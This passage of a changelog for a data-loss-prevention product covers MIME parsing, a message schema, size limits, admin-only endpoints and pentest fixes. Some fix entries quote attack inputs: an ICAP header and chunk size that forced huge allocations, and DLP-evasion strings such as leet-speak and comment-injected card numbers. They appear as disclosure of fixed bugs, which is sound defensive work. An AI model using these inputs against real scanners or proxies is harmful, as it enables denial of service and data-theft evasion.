### siphon-mail 0.1.0 (new crate)

- **refactor(api,milter): move the message/part model into a shared library.**
  It shipped inside siphon-api one release ago; the milter then needed the
  same model to write what siphon-api reads. siphon-api is a binary crate with
  no lib target, and giving it one would link its entire axum/tower stack into
  a milter that serves no HTTP.

  So the model gets its own crate — the only library under `crates/` — owning
  both its DDL (exported as `MIGRATION_SQL`, still registered and run by
  siphon-api, which owns migration ordering) and its DML. Keeping the CHECK
  constraint and the Rust enum that feeds it in one crate is the point: they
  are two lists of the same strings, and separate crates is how they drift.

  This also deletes a real duplication rather than testing around it. The
  milter briefly carried its own copy of the `Verdict` ladder, with a test
  asserting the two `as_str` tables agreed. Sharing the crate removes the
  possibility of drift instead of checking for it.

  `PartStatus::from_str` and `Verdict::from_str` are renamed to
  `from_sql_text` — clippy's `should_implement_trait` fires now that these are
  public library API, and the new name is more honest anyway: these parse the
  SQL/wire representation, not general user input, and return `Option` rather
  than `Result`.

- **feat(milter): persist messages, parts and verdicts.** Written *after* the
  MTA has been answered: it is holding the message on our reply, and a slow
  database must not extend the deadline that reply was computed under. Storage
  failures are logged and swallowed for the same reason — a message that has
  already been answered cannot be un-answered, and turning a storage outage
  into a mail outage should be a deliberate policy choice, not an accident.

  The queue ID (`{i}` macro) becomes the `ingest_key`, so an MTA retry
  resolves to the same message row (§2.2a). Verdict reconciliation is
  siphon-mail's `reconcile`, not reimplemented — the ladder that puts
  `indeterminate` above `clean` and below `flagged` has one definition, shared
  with the service that reads the rows back.

  No database is a supported deployment, not a degraded one: the milter still
  scans, decides and stamps. What it loses is the retry guard and the
  investigation record.

---

## 2026-09-05 — Message / message-parts model for the mail path

### siphon-api 2.9.0

- **feat(api): `messages` + `message_parts` schema and reconciliation
  (migration `0010_messages.sql`, `src/messages.rs`).**

  A message is not one scan — it is a tree of parts, each independently
  scannable, whose results reconcile into one verdict
  (`docs/architecture/email-dlp.md` §2). Nothing writes these tables yet;
  `siphon-smtp` does. They land first because §2 is explicit that the model
  is painful to retrofit, and because the fail-closed default of §4.4 makes
  MTA retries the normal operating mode rather than an edge case: every
  tempfail comes back as a redelivery, so the idempotency guarantees have to
  exist before the milter can lean on them.

  **Implementing it closed a gap in the design.** §2 said
  `UNIQUE (message_uuid, mime_path)` is the idempotency guard — true only if
  `message_uuid` is the *same* on the retry, which §2 never specified. Mint a
  fresh UUID per delivery attempt and the constraint protects nothing.

  `messages` therefore carries an `ingest_key` — an MTA-supplied identifier
  stable across delivery attempts (Postfix's queue ID) — with a partial unique
  index on `(tenant_id, ingest_key)`, so a redelivery resolves to the existing
  UUID. Three details that are easy to get wrong and are commented in place:
  `DO UPDATE` rather than `DO NOTHING` (the latter returns no row on conflict,
  so a retry would mint a second message anyway); `tenant_id NOT NULL DEFAULT
  'default'`, unlike the nullable column on scans/findings, because NULL never
  equals NULL in a unique index; and no ingest key meaning no retry
  protection, which is honest rather than a false match.

  `parts_completed` is recomputed from a `count(*) FILTER (WHERE status =
  'scanned')` rather than incremented — an increment double-counts a re-scanned
  part and reports a message complete while one is still pending.

  Verdict reconciliation is a pure function over part outcomes, taking the
  maximum severity on a ladder where `indeterminate` sits above `clean` and
  below `flagged`. Above clean because nineteen clean attachments and one that
  timed out is not a clean message; below flagged because a confirmed finding
  is the more actionable statement, and the incompleteness is still recorded
  in `parts_completed` and the part rows. So `indeterminate` surfaces exactly
  when it is the most severe thing true of a message: nothing found, not
  everything examined. An empty part list reconciles to `indeterminate`, never
  `clean`.

  Content is recorded but never used as a cross-message key: collapsing two
  parts with identical bytes is the §6 bypass, since a repeated corporate
  disclaimer would let an attacker suppress a scan by sending the same
  attachment twice.

  Retention is wired at the same time — `prune_messages()` runs on the
  existing daily schedule and window, with parts removed by `ON DELETE
  CASCADE`. A no-op until the milter writes, so the tables cannot quietly grow
  unbounded the moment they start being written.

  **Verified against a real Postgres 16**, not only by reading DDL. All ten
  migrations apply in order, and fifteen behavioural checks pass: retry
  resolves to the same UUID and creates no second row; the same queue ID under
  a different tenant stays a separate message; a null ingest key inserts
  separately; both CHECK constraints reject invalid values; a part retry
  updates in place; two parts with identical `content_hash` both survive;
  `parts_completed` counts only scanned parts and is stable across repeated
  reconciliation; delete cascades; and `prune_messages()` reports both counts
  while leaving recent messages alone. Fifteen Rust unit tests cover the
  verdict ladder and assert the enum strings match the SQL CHECK constraints,
  which is otherwise nothing but two lists of the same strings in two files.

---

## 2026-09-05 — Index the context envelope once per message

### siphon-core 2.8.0

- **perf(core): `ScanConfig::shared_envelope` — build the envelope index once
  per message instead of once per part.**

  Scanning a message part in isolation hides the rest of the message from
  context gating, so each part is scanned with an envelope built from the
  others. Correctness requires "the others": a part supplying its own context
  would promote a local keyword to envelope evidence and score it as though it
  came from elsewhere.

  That was implemented by rebuilding the envelope string per part, and the
  scanner then built an Aho-Corasick index over it per part. Both are linear
  in message size and ran once per part, so a message cost
  **O(parts × message bytes)**.

  Attachments hid it — a part with a filename contributes only that filename
  to the envelope. Inline text parts do not, and a `multipart/mixed` of a
  thousand `text/plain` parts is ordinary, legal MIME.

  `ParsedMessage::envelope_index()` now builds the envelope and its hit index
  once, recording each part's byte range; excluding a part is a range filter at
  query time, reusing the machinery proximity gating already has. Measured by
  `cargo run --release --bin mail_bench`, which runs both paths back to back on
  the same messages:

  | Inline parts | Message | Rebuilt | Shared | Shared per part |
  |---|---|---|---|---|
  | 50 | 1.5 MB | 0.51 s | 0.10 s | 2.08 ms |
  | 100 | 3 MB | 1.89 s | 0.20 s | 2.00 ms |
  | 200 | 6 MB | 7.26 s | 0.40 s | 1.98 ms |
  | 400 | 12 MB | 28.10 s | 0.81 s | 2.03 ms |

  Rebuilt per-part cost doubles as part count doubles; shared per-part cost is
  flat. At the MIME parser's 1000-part ceiling, extrapolated: ~176 s → ~2 s.

  This mattered beyond latency. Under the fail-closed mail policy recorded in
  `docs/architecture/email-dlp.md` §4.4, a cheap message that occupies a worker
  for minutes is not slow — it tempfails the mail flow.

  Every multi-part shape got faster, since all of them rebuilt at least once
  per part: a 2 MB CSV attachment 225 ms → 152 ms, a 1 MB PDF 71 ms → 50 ms, a
  200-part message 91 ms → 49 ms, single-worker mixed throughput 82 → 113
  msg/s.

  Additive. `context_envelope` keeps working unchanged and remains correct for
  scanning a single unit in isolation, where there is no message-wide pass to
  amortise against. Setting both is documented as caller error; `shared_envelope`
  wins rather than the two being merged, because merging would double-count
  evidence.

- **fix(core): exclusion applies to the pattern prefilter too.** The gated-
  pattern prefilter unions the envelope's keyword keys before any per-match
  check runs. With one index serving every part, the scanned part's own
  keywords are in that index, so the prefilter filters by range as well —
  without it a pattern activated on the part's own keyword would then be
  scored against the envelope downstream, defeating the exclusion entirely.

---

## 2026-09-04 — Raise the scanner input cap to 30 MB

### siphon-core 2.7.0

- **feat(core): raise `MAX_INPUT_SIZE` from 10 MB to 30 MB.** Now safe to do,
  and now effective everywhere — the two prerequisites landed first. The offset
  map moved to `u32` (2.5.0), halving the dominant allocation, and siphon-api
  stopped copying the cap as an inline literal at four call sites (2.8.1), so
  raising the constant actually changes what those handlers accept rather than
  leaving them rejecting at the old value.

  Sized from measurement rather than estimate. Peak RSS for a single scan:

  | Input | Peak RSS | Wall time |
  |---|---|---|
  | 5 MB | 189 MB | 0.79 s |
  | 9 MB | 211 MB | 1.18 s |
  | 20 MB | 279 MB | 2.16 s |
  | 30 MB | **336 MB** | **3.08 s** |

  Roughly 5.5 MB of RSS per MB of input. That is the number the pod limits are
  now sized from: at the previous 1Gi only two concurrent maximum-size scans
  fit before an OOM kill.

  A test pins the cap to the value the limits were sized for, so raising it
  again fails until someone re-measures — the cap and the memory limit are one
  decision, not two.

  This is the *text* cap, not an upload or message cap. siphon-fs still accepts
  larger uploads and extracts them; text beyond this is reported as
  `TEXT_EXCEEDS_SCANNER_LIMIT` with the file marked not scanned, never clean.

- **fix(core): `scanner::MAX_INPUT_SIZE` was a second, stale definition.**
  It carried its own `10 * 1024 * 1024`. Nothing in the workspace read it —
  the pipeline enforces the cap through `validation::validate_text_input` —
  so behaviour was correct, but it is a `pub` constant, and once the real cap
  moved it disagreed with enforcement by 3x. Any caller reaching for it to
  pre-check input would have rejected text the scanner accepts, which is
  exactly what the forthcoming mail path would have done.

  It is now a re-export of `validation::MAX_INPUT_SIZE`. Same path, same
  type, no breaking change — and a re-export cannot drift. New callers should
  use `siphon_core::validation::MAX_INPUT_SIZE` and never a literal.

### Helm chart 2.4.0

- **chore(chart): raise api and fs memory to 512Mi request / 2Gi limit.**
  Carries the cap change: 2Gi leaves room for roughly five concurrent
  maximum-size scans, which is the headroom a burst of large attachments
  needs. Other services are unchanged — icap has its own 10 MB body cap and
  postgres/nginx do not scan.

---

## 2026-09-04 — Shared MIME layer: .eml attachments were never scanned

### siphon-core 2.6.0

- **feat(core): `mime` — shared MIME decomposition.** Turns a raw RFC 5322
  message into a flat list of scannable parts, each addressed by dotted MIME
  path (`"2.1.4"`) rather than an ordinal, because MIME nests and a path stays
  stable across an MTA retry.

  Shared deliberately. The `.eml` extractor and the forthcoming mail path need
  the same walk, and two parsers disagreeing about what a message contains is
  a bypass: an attacker who makes our boundary handling differ from the
  recipient's MUA gets content past us that the recipient still sees. For the
  same reason the parsing itself is `mail-parser`'s rather than hand-rolled.

  Bounded throughout, since message structure is attacker-controlled: part
  count, nesting depth and total decoded bytes. Exceeding any of them emits a
  warning rather than truncating quietly — content that was not inspected must
  never be reported as clean. Malformed input yields a plain-text part rather
  than an error, so a scanner cannot be switched off by malforming its input.

  `ParsedMessage::context_envelope(path)` supplies the surrounding material for
  scanning one part in isolation, excluding the part itself so a part can never
  supply its own context and have a local keyword scored as though it came
  from elsewhere.

### siphon 2.3.0

- **fix(cli,security): `.eml` attachments were never scanned.** The EML
  extractor read the file as a UTF-8 string, scraped six headers, and appended
  the remaining lines as plain text. No boundary handling, no MIME walk, no
  transfer-encoding decode. A base64 attachment therefore reached the scanner
  still encoded, matched nothing, and the message came back clean.

  Demonstrated before fixing: an `.eml` whose attachment held
  `4111111111111111` returned two findings — the two header addresses — and
  missed the card entirely. The normalizer's base64 stage does not cover it,
  because MUAs wrap base64 at 76 columns and decoding wrapped base64 per token
  yields noise.

  The extractor now delegates to `siphon_core::mime` and runs each attachment
  through the full extractor registry, so a PDF, spreadsheet or archive
  attached to a message is read exactly as it would be if uploaded directly.
  An intermediate version of this fix only *named* attachments in a warning,
  which made the gap visible without closing it — the payload was still never
  scanned.

  Recursion is bounded by depth rather than by refusing nested mail: a
  forwarded message carrying a spreadsheet is ordinary traffic, and declining
  to open it would be the same class of gap. An attachment that fails
  extraction produces a warning, never silence.

  Also reads bytes rather than a UTF-8 `String`. Real mail carries 8-bit
  bodies and legacy charsets, and `read_to_string` turned a perfectly
  decodable message into a failed extraction.

---

## 2026-09-04 — Halve the offset map

### siphon-core 2.5.0

- **perf(core): store normalization offsets as `u32` instead of `usize`.** The
  offset map holds one entry per byte of normalized output, which makes it the
  largest allocation in the scan path — larger than the text being scanned.
  On 64-bit each entry cost 8 bytes, so a 10 MB input carried an ~80 MB map,
  and stages hold an input and an output map simultaneously.

  Halving the element width halves that. It is the change that makes raising
  the input cap survivable: at a 30 MB cap the map would have been ~240 MB per
  scan against a 1Gi pod limit, and is now ~120 MB.

  `Offset` and `OffsetMap` are named types rather than a bare `u32`, so the
  next change to this decision happens in one place. `to_offset` carries the
  narrowing: it asserts in debug — an offset that large means the input cap was
  bypassed, and that should surface in a test — and saturates in release, since
  a wrapped offset would point a finding at an unrelated part of the document,
  which is a silently wrong answer where a clamped one is merely imprecise at a
  boundary no real input reaches.

  Safe by construction: `MAX_INPUT_SIZE` is orders of magnitude below
  `u32::MAX`, and a test asserts the cap keeps a 16× margin so stages that
  expand text (NFKC can turn one character into several) cannot approach it.

  *Semver note:* `normalize_text` and `strip_zero_width` change their return
  type, which is breaking for a direct caller. Released as MINOR on the same
  basis as 2.4.0 — the crate is not published to any registry, and the only
  in-tree consumers outside the module are the scanner and two benchmarks that
  discard the map.

  No detection behaviour changes: spans still resolve to the caller's original
  bytes, which the integration, evasion, detection-quality, fp-probe and
  evadex-regression suites all exercise.

---

## 2026-09-04 — Size limits: one source of truth, and the extraction cliff made visible

### siphon-api 2.8.1

- **fix(api): take the scanner's size cap from siphon-core instead of copying
  it.** `req.text.len() > 10 * 1024 * 1024` appeared as an inline literal at
  four separate call sites — `/scan`, `/scan/batch`, and two others — rather
  than using `MAX_INPUT_SIZE`. Raising the constant in siphon-core would have
  changed what the scanner accepts while every one of those handlers kept
  rejecting at the old value, which is exactly the trap waiting for the
  planned 30 MB work.

  All four now read the constant. The `RequestBodyLimitLayer` was likewise a
  bare `11 * 1024 * 1024`; it is now `MAX_INPUT_SIZE + JSON_ENVELOPE_HEADROOM`,
  so the transport limit cannot end up below the text limit and reject a
  payload the scanner would have accepted. The batch error message derives its
  "MB" figure from the constant too, instead of saying 10 in prose.

  A test asserts the constant is read from siphon-core rather than redeclared
  locally, so this cannot silently drift apart again.

### siphon-fs 1.2.0

- **fix(fs): make the per-file cap default to the body limit.**
  `SIPHON_FS_MAX_FILE_SIZE_MB` defaulted to 500 MB against a
  `SIPHON_FS_BODY_LIMIT_MB` of 100 MB. Since the body layer rejects first, the
  per-file streaming check could never bind on a default install — the
  early-413-before-buffering behaviour it exists to provide was unreachable.
  It now defaults to the body limit and tracks it when that is raised; an
  explicit smaller value still wins, and an explicit larger one is permitted
  but warned about at startup.

- **feat(fs): report oversized extracted text as a coverage gap, not a
  failure.** The limits form a chain ending in a cliff: uploads are capped at
  100 MB and extraction at 100 MB, both an order of magnitude above the
  scanner's 10 MB. A large document could be accepted, written to disk and
  fully extracted before anything rejected it — and the rejection arrived as a
  generic `InputTooLarge`, which reads like a malformed request.

  siphon-fs now detects this itself and returns `TEXT_EXCEEDS_SCANNER_LIMIT`
  with both figures, plus a warning stating the file was **not scanned**. The
  distinction matters: the upload was well-formed and understood, it simply
  was not inspected, and an empty `findings` array here must never be read as
  clean.

- **feat(fs): log the whole size chain at startup.** Body limit, per-file cap
  and scanner cap are logged together, since only the smallest one on a given
  path actually binds and reading four env vars separately does not tell you
  which.

---

## 2026-09-04 — Scan accounting: stop dropping distinct scans; count all scanned traffic

### siphon-core 2.4.0

- **feat(core): context envelope — keep context-gated patterns working when
  one document is scanned as separate units.** Context gating is
  proximity-based *within a single scanned text*: a gated pattern fires only
  when a keyword sits within `context_distance` of the match. That silently
  breaks when a logical document arrives as separate parts. An email body
  reading "payroll bank account details attached" is in a different part from
  the spreadsheet of bare digits it describes, so the gate never opens and
  ~30% of the corpus (174 of 583 patterns) is unavailable for attachments —
  a false negative created purely by how the work was split.

  `ScanConfig::context_envelope` supplies the surrounding material (body,
  subject, filenames) as a second context source. Two properties make it
  evidence rather than a bypass:

  - **Local context is checked first and always wins**, so a match beside its
    keyword is never downgraded because an envelope was also supplied.
  - **Envelope context scores below local** (+0.10 vs +0.20). It is
    positionally unanchored: a keyword beside the match says *this number is
    an account number*, while the same keyword in a covering email says only
    that the message mentions account numbers. Crediting them equally would
    let one mention promote every long digit string in every attachment to
    full confidence.

  The Aho-Corasick prefilter also unions the envelope's keys — it runs before
  any per-match context check, so without that a gated pattern would be
  dropped for the whole scan and the feature would silently do nothing.

  `None` (default) preserves previous behaviour exactly; no existing score
  changes.

  *Semver note:* this adds a field to the public `ScanConfig`, which is
  strictly breaking for an external caller constructing it exhaustively.
  Released as MINOR because the crate is not published to any registry (path
  deps only) and every in-tree caller uses `..Default::default()`.

### siphon-api 2.8.0

- **fix(api,security): stop discarding distinct scans that share content.**
  `persist_scan` skipped storing any scan whose `input_hash` had been seen in
  the previous 60 seconds, to absorb client retries. It suppressed far more
  than retries. Identical content is not a duplicate event: two people mailing
  the same attachment are two events, and the same signature image across a
  thousand messages is a thousand events. The check also carried **no tenant
  predicate**, so one tenant scanning a document made another tenant's scan of
  it disappear — and it logged at `debug`, so the loss was invisible.

  On any channel where a stored scan backs a delivery decision, dropping one
  means clearing content that was never recorded as scanned. Idempotency now
  keys on `scan_id` via `ON CONFLICT (id) DO NOTHING`, which suppresses the
  case that is genuinely a duplicate — the same scan persisted twice — at no
  extra round trip. The old check cost a `SELECT` per scan whose scanned range
  grew with traffic.

  Suppressing a *client* retry needs a caller-supplied idempotency key, since
  `scan_id` is generated server-side per request; that is recorded as
  follow-up. Until then a retry records two rows: over-recording is
  recoverable, under-recording is not.

- **feat(api): `scan_rollup` — aggregate counters for all scanned traffic.**
  Detection rate needs a denominator, but a row per scan means recording that
  nothing was found for every clean scan — at mail-gateway volume, the
  overwhelming majority of the table and the one thing that would force a
  columnar tier. New `scan_rollup` table (migration `0009`) counts scans per
  `(hour, tenant, channel)`, so storage scales with time and cardinality
  rather than with traffic, while identified events keep full rows.

  Counters accumulate in process and flush on an interval as additive
  UPSERTs, so pods flush independently and their counts sum with no
  coordination. A failed flush restores drained buckets by merging rather than
  overwriting, so a database blip costs latency rather than counts.

  `oversize_skipped` and `scan_errors` are counted separately and deliberately
  excluded from `scans_total`: content that was never inspected must not
  inflate the denominator and quietly improve the apparent detection rate.

- **feat(api): `GET /v1/stats/throughput`.** The denominator side of detection
  metrics — `/v1/findings/stats` reports what was found, this reports what was
  looked at, including clean scans that store no row of their own. Returns raw
  counters per `(hour, tenant, channel)` plus derived `detection_rate`,
  `findings_per_scan`, `mean_duration_ms` and `coverage_gap`
  (`?hours=&tenant=&channel=`, admin-only, 30 req/min).

  Rates are computed on read rather than stored, so they cannot drift from the
  counts they summarise, and every rate is `null` rather than `0.0` when its
  denominator is zero — a rate over nothing is undefined, and `0.0` reads as
  "nothing was detected" rather than "nothing was scanned".

### siphon-fs 1.1.4

- **fix(fs): make scan persistence idempotent on `scan_id`.** siphon-fs never
  carried the content-hash dedup, but its scan insert had no conflict handling
  either, so the same `scan_id` written twice would duplicate every finding row
  hanging off it (`findings` has no unique constraint to conflict on). Now
  matches siphon-api: `ON CONFLICT (id) DO NOTHING`, and the findings loop is
  skipped when the scan was already stored.

---

## 2026-09-04

### siphon-api 2.7.0

- **feat(api): `SIPHON_AUDIT_CHAIN_SEED` resumes the audit chain on hosts with
  no durable disk.** The tamper-evident HMAC chain persisted its tail to
  `SIPHON_AUDIT_TAIL_PATH`, a local file. On a host whose filesystem does not
  survive a restart — Cloudflare Containers, scratch-FS pods — that file is
  gone on every cold start, so the chain silently restarted and the
  tamper-evidence it exists to provide was lost across restarts.

  An external store can now hand the last tail signature it observed back to
  the process at startup, and the first event of the new process links to it.
  `RotatingFileAuditHandler::with_seeded_chain()` already existed in
  siphon-core; it simply had no path from configuration.

  Precedence is deliberate: the seed is applied *before* the tail file, so a
  live tail written by the running process — strictly fresher than anything an
  external drain has observed — still wins, and the seed only takes effect on
  a genuinely cold start. A non-hex seed is refused with a warning and starts
  a fresh chain rather than linking to garbage.

  No behaviour change when the variable is unset.

---

## 2026-09-03 — Security: section-hdr OOM fix in siphon-icap; admin gate on patterns/categories + siphon-fs overrides/reload

### siphon-icap 0.1.2

- **fix(icap,security): cap encapsulated section-header allocation.**
  Non-body ICAP sections (`req-hdr`, `res-hdr`) were read with
  `vec![0u8; bytes_to_read]` where `bytes_to_read` was derived from
  attacker-supplied `Encapsulated` header offsets — no size limit existed.
  Sending `Encapsulated: req-hdr=0, null-body=1073741824` caused a 1 GB
  allocation before any I/O. The section-read path now rejects any declared
  size above 1 MiB (generous for HTTP headers) with an `InvalidData` I/O
  error that closes the connection.

### siphon-api 2.6.4

- **fix(api,security): gate `GET /v1/patterns` and `GET /v1/categories` behind
  `RequireAdminAction`.** Both endpoints were callable by any valid bearer key.
  They return the full regex surface — exact pattern strings, confidence
  thresholds, context requirements — giving any authenticated caller a precise
  map for engineering evasion inputs. Endpoints are now admin-only.

### siphon-fs 1.1.3

- **fix(fs,security): gate `POST /v1/overrides/reload` behind admin key.**
  The endpoint was accessible to any authenticated caller. A `RequireAdminAction`
  extractor now validates the bearer token against `SIPHON_ADMIN_KEY` (falls back
  to `SIPHON_API_KEY` in single-key deployments). Unauthorized calls receive 403.

---

## 2026-09-03 — Security: OOM + connection-exhaustion fixes in siphon-icap; admin gate on EDM/LSH vault endpoints

### siphon-icap 0.1.1

- **fix(icap,security): cap individual chunk size before allocation.**
  A malicious ICAP client could announce an enormous chunk size (e.g., `ffffffff`
  in the hex size field), causing the drain path to allocate gigabytes on the heap
  before any cap check fired. `read_chunked_buf` now rejects any chunk whose hex
  size exceeds 64 MiB with an I/O error, closing the connection. Drain path
  switched from `vec![0u8; size]` to a fixed 8 KiB scratch buffer to avoid any
  large allocation regardless.

- **fix(icap,security): bound concurrent connections via semaphore.**
  `accept_loop` spawned an unbounded number of Tokio tasks — a single attacker
  could exhaust memory/thread-pool by opening many connections simultaneously.
  A `tokio::sync::Semaphore` now caps concurrent connections at
  `SIPHON_ICAP_MAX_CONNECTIONS` (default 256). Connections beyond the limit are
  dropped immediately with a warning log.

### siphon-api 2.6.3

- **fix(api,security): gate `GET /v1/edm` and `GET /v1/lsh` behind
  `RequireAdminAction`.** Both vault-listing endpoints were callable by any
  authenticated user. Even though the current responses are stubs, they expose
  internal DLP configuration surface and establish a precedent for future vault
  enumeration. Endpoints are now admin-only.

---

## 2026-09-03 — RBAC hardening: admin gate on eight additional endpoints + streaming audit

### siphon-api 2.6.2

- **fix(api,security): gate `GET /v1/audit` behind `RequireAdminAction`.** Audit
  events contain source IPs, operation metadata, and timing of every scan — any
  authenticated caller could enumerate the full audit ring. Endpoint is now
  admin-only.

- **fix(api,security): gate `GET /v1/allowlist` behind `RequireAdminAction`.**
  The allowlist contains the exact text strings and regex patterns that cause the
  scanner to suppress findings — exposing this to non-admins hands callers a
  complete DLP bypass map. Endpoint is now admin-only.

- **fix(api,security): gate `GET /v1/overrides/current` and `GET
  /v1/overrides/disk` behind `RequireAdminAction`.** Both endpoints return the
  live and on-disk pattern override configs (disabled patterns, field overrides,
  runtime regex swaps). Previously readable by any authenticated caller. Now
  admin-only.

- **fix(api,security): gate `GET /v1/policies` behind `RequireAdminAction`.**
  The response includes `source` — the `SIPHON_POLICIES_DIR` filesystem path —
  and the full policy list (baseline configurations). Previously readable by any
  authenticated caller. Now admin-only.

- **fix(api,security): gate `GET /v1/metrics` behind `RequireAdminAction`.**
  Metrics (uptime, scan totals, error counts, pattern counts) are operational
  state useful for fingerprinting the scanner. Now admin-only.

- **fix(api,security): gate `GET /v1/ratelimit` behind `RequireAdminAction`.**
  Returns active bucket counts that could be used to time attacks. Now
  admin-only.

- **fix(api,security): gate `GET /v1/version` behind `RequireAdminAction`.**
  Returns `target_triple`, `rust_version`, and `build_profile` — build
  fingerprinting info. Now admin-only.

- **fix(api,compliance): emit SCAN audit events from `POST /scan/stream`.**
  Streaming scans were not recorded in the audit log, creating a PCI-DSS gap
  where significant scan activity was invisible. `scan_stream` now emits a SCAN
  audit event (with source IP, finding count, duration) on success and on error.

---

## 2026-09-03 — siphon-icap: network DLP via ICAP proxy integration

### siphon-icap 0.1.0

- **feat(icap): initial ICAP/1.0 server — network DLP via proxy integration.**
  New crate (`crates/siphon-icap/`) that lets any ICAP-capable HTTP proxy
  (Squid, nginx ICAP module, Blue Coat, Zscaler, McAfee Web Gateway) offload
  DLP inspection to Siphon without changing application code. The proxy
  connects to `icap://<host>:1344/dlp` and sends every HTTP request or
  response; Siphon scans the body and either allows or blocks.

  Supported methods: `OPTIONS`, `REQMOD` (outgoing request body), `RESPMOD`
  (incoming response body). Two modes: `flag` (annotate findings in
  `X-DLP-Findings` / `X-DLP-Categories` headers and allow) and `block`
  (return a synthetic HTTP 403 block page to the proxy).

  Security: `SIPHON_ICAP_ALLOWED_NETS` (comma-separated IP/CIDR) is required
  at startup — the service refuses to start without it, since ICAP has no
  built-in auth layer. Connections from IPs outside the list are dropped
  immediately. JSON audit line emitted to stdout for every REQMOD/RESPMOD.

  Binary bodies (> 30% non-printable bytes in first 512) and oversized bodies
  (> `SIPHON_ICAP_MAX_BODY_BYTES`, default 10 MB) pass through unscanned with
  a 204 No Content response. ICAP keep-alive is supported.

---

## 2026-09-03 — RBAC hardening: admin gate on six unprotected endpoints

### siphon-api 2.6.1

- **fix(api,security): gate `GET /v1/overrides/history` and `GET
  /v1/overrides/content` behind `RequireAdminAction`.** Previously any
  authenticated caller could enumerate backup file paths and read their contents.
  Both endpoints now require the admin role.

- **fix(api,security): gate `GET /v1/integrations` behind `RequireAdminAction`.**
  The endpoint returns the active SIEM URL (which may embed credentials) and is
  now restricted to admins.

- **fix(api,security): gate `GET /v1/lsh/history` behind `RequireAdminAction`.**
  Also added to `endpoint_rate_limit()` at 30 req/min — it runs an up-to-1000-row
  DB query and was not previously covered by the per-endpoint throttle.

- **fix(api,security): gate `GET /v1/k8s/pods` behind `RequireAdminAction` (both
  feature variants).** Any authenticated caller could previously enumerate the
  cluster pod inventory. Fix applied to both the k8s-roll and stub variants.

- **fix(api,security): `POST /v1/scan/explain` — sanitise 500 error body and
  emit audit events.** Internal scan engine errors were reflected verbatim in the
  response body. The body now returns a static `"scan processing failed"` string;
  the raw error is logged internally. AUDIT events are emitted on both success
  and failure paths.

---

## 2026-09-03 — Key rotation, tenant isolation, pg-first aggregation, fs rate limiter

### siphon-fs 1.1.2

- **fix(fs): add per-IP and per-key rate limiting to `POST /scan` and all
  authenticated endpoints.** siphon-fs previously had no rate limiter — file
  uploads to `POST /scan` were unbounded, creating a DoS and log-flooding
  vector. A sliding-window `RateLimiter` (matching siphon-api's implementation)
  now gates every request except `/health` and `/ready`. The global cap defaults
  to **30 req/min** per IP (lower than siphon-api's 120 because file uploads are
  heavier than text scans). Configure with `SIPHON_FS_RATE_LIMIT`. Bearer-token
  hash is used as a secondary bucket so a compromised key cannot exhaust quota
  for other callers behind a shared IP. Exceeding either bucket returns `429 Too
  Many Requests`.

### siphon-api 2.6.0

- **feat(api): zero-downtime API key rotation via `SIPHON_API_KEY_SECONDARY`.**
  Set the secondary key on all pods while clients migrate; both keys are accepted
  in parallel via constant-time XOR-fold (no timing oracle). Promote the new key
  to `SIPHON_API_KEY` and clear the secondary once all clients are updated. See
  `SECURITY.md` for the rotation procedure.

- **feat(api): tenant policy isolation on scan requests.** When
  `X-Siphon-Tenant` is present, `POST /scan` and `POST /scan/batch` now look up
  the matching policy by name and apply its `min_confidence`, `require_context`,
  and `categories` as a per-request baseline. Caller options override the policy
  baseline when set.

- **feat(api): tenant-scoped DB queries on `GET /v1/findings/pg` and
  `GET /v1/findings/export`.** Both endpoints now filter by `tenant_id` when
  `X-Siphon-Tenant` is present, preventing cross-tenant data leakage. Admin
  calls without the header retain full cross-tenant visibility.

- **feat(api,c2): postgres-first findings aggregation in C2 dashboard.**
  `useFindingsUnion` now tries `/v1/findings/pg` first (durable, cross-pod
  authoritative view) and falls back to the per-pod in-memory ring only when
  the postgres endpoint is unavailable.

## 2026-09-03 — purple-team remediations (evasion + startup guards)

A parallel purple-team exercise (separate session). Merged after the main wave.

### siphon-core 2.3.2

- **BYPASS-07: expand the leet-speak map.** Added `|`→`l`, `$`→`s`, and `€`
  (U+20AC)→`e`. The 14-entry map missed these, so payloads like `$0ci@l
  $ecur1ty` slipped past leet normalization.
- **BYPASS-12: strip non-empty CSS/HTML comments.** `strip_comments` matched
  only the empty literal forms `/**/` and `<!---->`; it now scans and strips any
  `/* ... */` or `<!-- ... -->` regardless of interior content, closing the
  comment-injection evasion family (e.g. `4111/*junk*/1111...`). Unterminated
  openers are left as literal text.

### siphon-api 2.5.3

- **GAP-01: refuse `SIPHON_ALLOW_UNAUTHENTICATED` on a non-loopback bind.** If
  `SIPHON_BIND` is not `127.0.0.1`/`::1`/`localhost`, the service now exits at
  startup rather than serving an open API on a network interface. The flag stays
  valid for loopback local dev.
- **GAP-07: require `SIPHON_AUDIT_LOG_PATH` in production.** An in-memory ring is
  not durable enough for a PCI-DSS audit trail; the service exits if the path is
  unset and `SIPHON_DEV_MODE` is not `true`.

---

## 2026-09-03 — pod-to-pod mTLS on by default

### Helm chart 2.3.0

- **feat(chart): default `global.linkerd.enabled=true`.** Pod-to-pod traffic —
  including siphon-fs file uploads, which carry the sensitive data the scanner
  detects and cross the pod network with no service-level TLS — is now
  mTLS-encrypted and mutually authenticated by default via Linkerd sidecar
  injection. **Requires the Linkerd control plane installed in the cluster**
  (`linkerd install`); the inject annotation is inert without it, so a cluster
  with no Linkerd must install it or knowingly set the flag back to false and
  secure the hops another way. The default-deny NetworkPolicy (already on)
  complements this. NOTES.txt now confirms mTLS when on and warns when off;
  README documents the prerequisite and verification (`linkerd viz stat`).
  Chart `version` 2.2.0 → 2.3.0; `appVersion` stays 2.2.4 (no crate moved).

---

## 2026-09-03 — pentest wave PT-1..PT-6 + service hardening

A parallel adversarial pentest (separate session). Merged alongside the CORS /
archive / SSN wave; the shared `siphon-fs` CORS default was reconciled to keep
the `SIPHON_ALLOW_PERMISSIVE_CORS` dev opt-in, and HSTS-over-HTTP was removed.

### siphon-api 2.5.2 (also carries)

- **PT-1**: gate `GET /v1/findings`, `/v1/findings/pg`, `/v1/findings/stats`,
  `/v1/evadex/runs`, `/v1/evadex/runs/stats` behind `RequireAdminAction`. These
  five read handlers had no RBAC check — any valid key could dump the full
  unredacted finding stream, acute once multi-key role mapping ships.
- **PT-2**: the `contains` filter now searches category / sub_category only, not
  raw `matched_text`, closing a boolean-oracle against stored PAN/SSN values.
- **PT-4** (surfacing): `ring_evictions_total` exposed in `/v1/health/detailed`.
- **PT-5**: `variant_value` redacted (first-4 + `****`) before INSERT into
  `evadex_findings`, removing plaintext PAN/SSN from the Postgres test table.

### siphon-core 2.3.1 (also carries)

- **PT-4**: `FindingsRing::push()` logs and increments an `AtomicU64` eviction
